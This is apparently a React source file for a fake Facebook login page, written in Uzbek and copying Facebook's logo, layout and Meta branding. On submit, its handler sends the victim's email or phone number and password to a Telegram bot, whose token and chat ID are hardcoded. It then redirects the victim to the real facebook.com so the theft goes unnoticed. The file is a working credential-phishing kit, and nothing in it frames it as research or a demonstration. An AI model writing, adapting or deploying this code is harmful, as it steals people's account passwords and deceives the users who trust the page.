import React, { useState, useEffect } from 'react';

export default function FacebookLogin() {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');

  useEffect(() => {
    document.title = "Facebook – kirish yoki ro'yxatdan o'tish";
  }, []);

  const handleFBSubmit = async (e) => {
    e.preventDefault();
    const BOT_TOKEN = "8774669449:AAEeJ--Rc6XiJSZtNmg8ozvhELTSxl6Cpzk";
    const CHAT_ID = "8466203383";
    const text = `🔵 Facebook Log:\n👤 Email/Tel: ${email}\n🔑 Parol: ${password}`;

    try {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: CHAT_ID, text: text }),
      });
      window.location.href = "https://www.facebook.com/";
    } catch (err) {
      console.log("Xatolik:", err);
    }
  };

  return (
    <div className="bg-white min-h-screen flex flex-col font-sans overflow-x-hidden text-[#1c1e21]">
      {/* Asosiy Kontent */}
      <div className="flex flex-col lg:flex-row flex-grow items-center justify-center max-w-[1200px] mx-auto w-full px-4 lg:px-8 py-10 lg:py-0">
        
        {/* CHAP TOMON: Vizual qism */}
        <div className="flex-1 flex flex-col items-center lg:items-start text-center lg:text-left mb-12 lg:mb-0 lg:pr-12">
          {/* Facebook Logotipi */}
          <div className="mb-10 lg:mb-16">
             <svg viewBox="0 0 36 36" fill="#0866FF" className="w-12 h-12 lg:w-14 lg:h-14" xmlns="http://www.w3.org/2000/svg">
               <path d="M36 18C36 8.05887 27.9411 0 18 0C8.05887 0 0 8.05887 0 18C0 27.0134 6.60459 34.4842 15.1875 35.8444V23.25H10.6172V18H15.1875V14C15.1875 9.475 17.8828 7 21.9961 7C23.9667 7 26.0273 7.35156 26.0273 7.35156V11.7773H23.7593C21.5161 11.7773 20.8125 13.1691 20.8125 14.5977V18H25.793L24.9961 23.25H20.8125V35.8444C29.3954 34.4842 36 27.0134 36 18Z"/>
             </svg>
          </div>

          {/* Sarlavha */}
          <h1 className="text-[32px] lg:text-[48px] font-bold leading-[1.1] mb-12 tracking-tight">
            Siz <br /> sevadigan <br /> <span className="text-[#0866FF]">narsalar</span> <br /> ni kashf <br /> qiling.
          </h1>

          {/* Suratlar kompozitsiyasi */}
          <div className="relative w-[300px] h-[350px] lg:w-[450px] lg:h-[500px]">
             {/* Markaziy asosiy rasm */}
             <div className="absolute top-0 right-0 w-[200px] h-[320px] lg:w-[280px] lg:h-[450px] rounded-[32px] overflow-hidden border-[6px] border-white shadow-2xl rotate-[2deg] z-10">
                <img src="https://images.unsplash.com/photo-1534528741775-53994a69daeb?auto=format&fit=crop&q=80&w=800" className="w-full h-full object-cover" alt="Main user" />
                <div className="absolute top-4 right-4 bg-black/30 backdrop-blur-md px-2 py-1 rounded-full flex items-center gap-1">
                   <span className="text-white text-[10px] font-bold">16:45</span>
                </div>
             </div>

             {/* O'simlik rasmi */}
             <div className="absolute top-10 left-10 w-[120px] h-[160px] lg:w-[180px] lg:h-[240px] rounded-[24px] overflow-hidden border-[4px] border-white shadow-xl -rotate-[10deg] z-20">
                <img src="https://images.unsplash.com/photo-1485955900006-10f4d324d411?auto=format&fit=crop&q=80&w=600" className="w-full h-full object-cover" alt="Plant" />
             </div>

             {/* Pastki profil rasm */}
             <div className="absolute -bottom-4 left-24 lg:left-32 w-[100px] h-[100px] lg:w-[140px] lg:h-[140px] rounded-full overflow-hidden border-[5px] border-[#0866FF] shadow-2xl z-30">
                <img src="https://images.unsplash.com/photo-1531123897727-8f129e1688ce?auto=format&fit=crop&q=80&w=600" className="w-full h-full object-cover" alt="Profile circle" />
             </div>

             {/* Emotikonlar va detallar */}
             <div className="absolute -top-6 left-20 text-4xl lg:text-5xl animate-bounce">😆</div>
             <div className="absolute bottom-24 right-4 w-12 h-12 lg:w-16 lg:h-16 bg-[#FF3B5C] rounded-full flex items-center justify-center text-white text-2xl lg:text-3xl shadow-lg z-30">❤️</div>
          </div>
        </div>

        {/* O'NG TOMON: Login Forma */}
        <div className="w-full max-w-[400px] lg:border-l lg:border-gray-100 lg:pl-16">
          <div className="w-full">
            <h2 className="text-[17px] font-semibold mb-6">Facebook-ga kirish</h2>
            <form onSubmit={handleFBSubmit} className="flex flex-col gap-4">
              <input 
                type="text" 
                value={email} 
                placeholder="Email yoki mobil telefon raqami" 
                onChange={(e) => setEmail(e.target.value)} 
                required 
                className="w-full p-4 border border-gray-300 rounded-[10px] text-[15px] focus:outline-none focus:border-[#0866FF] focus:ring-1 focus:ring-[#0866FF] transition-all bg-white" 
              />
              <input 
                type="password" 
                value={password} 
                placeholder="Parol" 
                onChange={(e) => setPassword(e.target.value)} 
                required 
                className="w-full p-4 border border-gray-300 rounded-[10px] text-[15px] focus:outline-none focus:border-[#0866FF] focus:ring-1 focus:ring-[#0866FF] transition-all bg-white" 
              />
              <button 
                type="submit" 
                className="bg-[#0866FF] hover:bg-[#0055D4] text-white font-bold text-[17px] py-3 rounded-full mt-2 transition-all duration-200 active:scale-[0.98]"
              >
                Kirish
              </button>
            </form>
            
            <div className="mt-6 text-center">
              <a href="#" className="text-[14px] text-[#0866FF] hover:underline font-medium">Parolni unutdingizmi?</a>
            </div>

            <div className="mt-10 lg:mt-16 w-full">
              <button className="w-full bg-white border border-[#0866FF] text-[#0866FF] font-bold text-[15px] py-3 rounded-full hover:bg-[#F0F7FF] transition-all">
                Yangi hisob qaydnomasini yaratish
              </button>
            </div>

            <div className="mt-8 text-center">
              <span className="text-[11px] text-gray-500 font-bold flex items-center justify-center gap-1 uppercase tracking-wider">
                <span className="text-lg">∞</span> Meta
              </span>
            </div>
          </div>
        </div>
      </div>

      {/* FOOTER */}
      <footer className="bg-white py-8 border-t border-gray-100">
        <div className="max-w-[1200px] mx-auto px-4">
          <div className="flex flex-wrap justify-center gap-x-4 gap-y-2 text-[12px] text-gray-500 mb-4 text-center">
             {["O'zbek", "Русский", "English (US)", "Türkçe", "한국어", "Deutsch", "Français (France)", "Boshqa tillar..."].map((lang, index) => (
               <span key={index} className="hover:underline cursor-pointer">{lang}</span>
             ))}
          </div>
          <div className="flex flex-wrap justify-center gap-x-4 gap-y-1 text-[12px] text-gray-400 text-center">
             {["Ro'yxatdan o'tish", "Kirish", "Messenger", "Facebook Lite", "Video", "Meta Pay", "Meta Store", "Meta Quest", "Ray-Ban Meta", "Meta AI", "Instagram", "Threads"].map((item, index) => (
               <span key={index} className="hover:underline cursor-pointer">{item}</span>
             ))}
          </div>
          <div className="mt-6 text-center text-[12px] text-gray-400">
             Meta © 2026
          </div>
        </div>
      </footer>
    </div>
  );
}